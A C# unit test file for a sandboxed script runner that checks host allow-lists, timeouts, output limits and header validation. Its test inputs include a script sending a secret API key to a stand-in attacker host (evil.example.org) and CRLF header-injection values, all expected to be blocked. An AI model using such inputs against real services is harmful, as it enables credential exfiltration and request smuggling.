using System.Text.Json;
using EinkTerminal.Apps.UnitTests.Support;
using EinkTerminal.Infrastructure.Apps.Options;
using EinkTerminal.Infrastructure.Apps.Scripting;
using Microsoft.Extensions.Options;

namespace EinkTerminal.Apps.UnitTests;

public sealed class JintDataScriptRunnerTests
{
    private static readonly JsonDocument Settings = JsonDocument.Parse("{\"location\":\"Amsterdam\"}");
    private static readonly JsonDocument Secrets = JsonDocument.Parse("{\"apiKey\":\"secret123\"}");
    private static readonly string[] NoHosts = [];

    [Test]
    public async Task given_a_script_that_returns_data_when_run_then_the_object_is_returned()
    {
        var runner = Runner(new AppsOptions());

        var result = await runner.RunAsync(
            "function data(ctx){ return { city: ctx.settings.location, key: ctx.secrets.apiKey }; }",
            Settings,
            Secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsSuccess).IsTrue();
        await Assert.That(result.Value.RootElement.GetProperty("city").GetString()).IsEqualTo("Amsterdam");
        await Assert.That(result.Value.RootElement.GetProperty("key").GetString()).IsEqualTo("secret123");
    }

    [Test]
    public async Task given_a_script_without_a_data_function_when_run_then_it_reports_no_entry()
    {
        var runner = Runner(new AppsOptions());

        var result = await runner.RunAsync("var x = 1;", Settings, Secrets, NoHosts, CancellationToken.None);

        await Assert.That(result.IsFailure).IsTrue();
        await Assert.That(result.Error.Code).IsEqualTo("app.data_script.no_entry");
    }

    [Test]
    public async Task given_a_script_that_touches_the_clr_when_run_then_it_fails()
    {
        var runner = Runner(new AppsOptions());

        var result = await runner.RunAsync(
            "function data(){ return System.Environment.MachineName; }",
            Settings,
            Secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsFailure).IsTrue();
        await Assert.That(result.Error.Code).IsEqualTo("app.data_script.failed");
    }

    [Test]
    public async Task given_a_script_that_never_ends_when_run_then_it_is_stopped()
    {
        var runner = Runner(new AppsOptions { DataScriptMaxStatements = 2000 });

        var result = await runner.RunAsync(
            "function data(){ while(true){} }",
            Settings,
            Secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsFailure).IsTrue();
        await Assert.That(result.Error.Code).IsEqualTo("app.data_script.timed_out");
    }

    [Test]
    public async Task given_a_script_that_returns_too_much_when_run_then_it_is_rejected()
    {
        var runner = Runner(new AppsOptions { DataScriptMaxOutputBytes = 8 });

        var result = await runner.RunAsync(
            "function data(){ return { big: 'aaaaaaaaaaaaaaaaaaaaaaaaaaaa' }; }",
            Settings,
            Secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsFailure).IsTrue();
        await Assert.That(result.Error.Code).IsEqualTo("app.data_script.output_too_large");
    }

    [Test]
    public async Task given_a_fetch_to_a_disallowed_host_when_run_then_it_is_blocked()
    {
        var options = new AppsOptions { AllowedDataHosts = ["api.example.com"] };
        var http = new FakeAppDataHttpClient("{\"ok\":true}");
        var runner = new JintDataScriptRunner(Options.Create(options), http);

        var result = await runner.RunAsync(
            "function data(ctx){ return { v: ctx.http.getText('https://evil.example.org/x') }; }",
            Settings,
            Secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsFailure).IsTrue();
        await Assert.That(result.Error.Code).IsEqualTo("app.data_script.host_not_allowed");
        await Assert.That(http.Requests.Count).IsEqualTo(0);
    }

    [Test]
    public async Task given_a_fetch_to_an_allowed_host_when_run_then_the_data_is_used()
    {
        var options = new AppsOptions { AllowedDataHosts = ["api.example.com"] };
        var http = new FakeAppDataHttpClient("{\"ok\":true}");
        var runner = new JintDataScriptRunner(Options.Create(options), http);

        var result = await runner.RunAsync(
            "function data(ctx){ return ctx.http.getJson('https://api.example.com/x'); }",
            Settings,
            Secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsSuccess).IsTrue();
        await Assert.That(result.Value.RootElement.GetProperty("ok").GetBoolean()).IsTrue();
        await Assert.That(http.Requests.Count).IsEqualTo(1);
    }

    [Test]
    public async Task given_request_headers_to_an_allowed_host_when_run_then_they_are_sent()
    {
        var options = new AppsOptions { AllowedDataHosts = ["api.example.com"] };
        var http = new FakeAppDataHttpClient("{\"ok\":true}");
        var runner = new JintDataScriptRunner(Options.Create(options), http);

        var result = await runner.RunAsync(
            "function data(ctx){ return ctx.http.getJson('https://api.example.com/x', " +
            "{ headers: { Authorization: 'Bearer ' + ctx.secrets.apiKey } }); }",
            Settings,
            Secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsSuccess).IsTrue();
        await Assert.That(http.Headers.Count).IsEqualTo(1);
        await Assert.That(http.Headers[0]["Authorization"]).IsEqualTo("Bearer secret123");
    }

    [Test]
    public async Task given_headers_to_a_disallowed_host_when_run_then_nothing_is_sent()
    {
        var options = new AppsOptions { AllowedDataHosts = ["api.example.com"] };
        var http = new FakeAppDataHttpClient("{\"ok\":true}");
        var runner = new JintDataScriptRunner(Options.Create(options), http);

        var result = await runner.RunAsync(
            "function data(ctx){ return ctx.http.getJson('https://evil.example.org/x', " +
            "{ headers: { Authorization: 'Bearer ' + ctx.secrets.apiKey } }); }",
            Settings,
            Secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsFailure).IsTrue();
        await Assert.That(result.Error.Code).IsEqualTo("app.data_script.host_not_allowed");
        await Assert.That(http.Requests.Count).IsEqualTo(0);
    }

    [Test]
    public async Task given_a_per_app_host_inside_the_global_scope_when_run_then_it_is_allowed()
    {
        var options = new AppsOptions { AllowedDataHosts = ["example.com"] };
        var http = new FakeAppDataHttpClient("{\"ok\":true}");
        var runner = new JintDataScriptRunner(Options.Create(options), http);

        var result = await runner.RunAsync(
            "function data(ctx){ return ctx.http.getJson('https://api.example.com/x'); }",
            Settings,
            Secrets,
            ["api.example.com"],
            CancellationToken.None);

        await Assert.That(result.IsSuccess).IsTrue();
        await Assert.That(http.Requests.Count).IsEqualTo(1);
    }

    [Test]
    public async Task given_a_global_host_outside_the_per_app_scope_when_run_then_it_is_blocked()
    {
        var options = new AppsOptions { AllowedDataHosts = ["example.com"] };
        var http = new FakeAppDataHttpClient("{\"ok\":true}");
        var runner = new JintDataScriptRunner(Options.Create(options), http);

        var result = await runner.RunAsync(
            "function data(ctx){ return ctx.http.getJson('https://other.example.com/x'); }",
            Settings,
            Secrets,
            ["api.example.com"],
            CancellationToken.None);

        await Assert.That(result.IsFailure).IsTrue();
        await Assert.That(result.Error.Code).IsEqualTo("app.data_script.host_not_allowed");
        await Assert.That(http.Requests.Count).IsEqualTo(0);
    }

    [Test]
    public async Task given_a_per_app_host_outside_the_global_scope_when_run_then_it_is_blocked()
    {
        var options = new AppsOptions { AllowedDataHosts = ["api.example.com"] };
        var http = new FakeAppDataHttpClient("{\"ok\":true}");
        var runner = new JintDataScriptRunner(Options.Create(options), http);

        var result = await runner.RunAsync(
            "function data(ctx){ return ctx.http.getJson('https://api.other.com/x'); }",
            Settings,
            Secrets,
            ["api.other.com"],
            CancellationToken.None);

        await Assert.That(result.IsFailure).IsTrue();
        await Assert.That(result.Error.Code).IsEqualTo("app.data_script.host_not_allowed");
        await Assert.That(http.Requests.Count).IsEqualTo(0);
    }

    [Test]
    public async Task given_an_invalid_header_name_when_run_then_it_is_rejected()
    {
        var options = new AppsOptions { AllowedDataHosts = ["api.example.com"] };
        var http = new FakeAppDataHttpClient("{\"ok\":true}");
        var runner = new JintDataScriptRunner(Options.Create(options), http);

        var result = await runner.RunAsync(
            "function data(ctx){ return ctx.http.getJson('https://api.example.com/x', " +
            "{ headers: { 'Bad\\r\\nName': 'value' } }); }",
            Settings,
            Secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsFailure).IsTrue();
        await Assert.That(result.Error.Code).IsEqualTo("app.data_script.header_invalid");
        await Assert.That(http.Requests.Count).IsEqualTo(0);
    }

    [Test]
    public async Task given_an_invalid_header_value_when_run_then_it_is_rejected()
    {
        var options = new AppsOptions { AllowedDataHosts = ["api.example.com"] };
        var http = new FakeAppDataHttpClient("{\"ok\":true}");
        var runner = new JintDataScriptRunner(Options.Create(options), http);

        var result = await runner.RunAsync(
            "function data(ctx){ return ctx.http.getJson('https://api.example.com/x', " +
            "{ headers: { Authorization: 'Bearer good\\r\\nInjected: evil' } }); }",
            Settings,
            Secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsFailure).IsTrue();
        await Assert.That(result.Error.Code).IsEqualTo("app.data_script.header_invalid");
        await Assert.That(http.Requests.Count).IsEqualTo(0);
    }

    [Test]
    public async Task given_a_rejected_secret_header_when_run_then_the_secret_is_not_in_the_error()
    {
        var options = new AppsOptions { AllowedDataHosts = ["api.example.com"] };
        var http = new FakeAppDataHttpClient("{\"ok\":true}");
        var runner = new JintDataScriptRunner(Options.Create(options), http);
        var secrets = JsonDocument.Parse("{\"token\":\"topsecret-value\"}");

        var result = await runner.RunAsync(
            "function data(ctx){ return ctx.http.getJson('https://api.example.com/x', " +
            "{ headers: { Authorization: ctx.secrets.token + '\\r\\nInjected: evil' } }); }",
            Settings,
            secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.IsFailure).IsTrue();
        await Assert.That(result.Error.Code).IsEqualTo("app.data_script.header_invalid");
        await Assert.That(result.Error.Message.Contains("topsecret-value")).IsFalse();
    }

    private static JintDataScriptRunner Runner(AppsOptions options) =>
        new(Options.Create(options), new FakeAppDataHttpClient("{}"));

    [Test]
    public async Task given_a_dictionary_secret_when_run_then_the_script_can_walk_its_entries()
    {
        var runner = Runner(new AppsOptions());
        var secrets = JsonDocument.Parse("{\"feeds\":{\"Work\":\"https://example.com/a.ics\",\"Home\":\"https://example.com/b.ics\"}}");

        var result = await runner.RunAsync(
            "function data(ctx){ return { names: Object.keys(ctx.secrets.feeds).join(',') }; }",
            Settings,
            secrets,
            NoHosts,
            CancellationToken.None);

        await Assert.That(result.Value.RootElement.GetProperty("names").GetString()).IsEqualTo("Work,Home");
    }
}
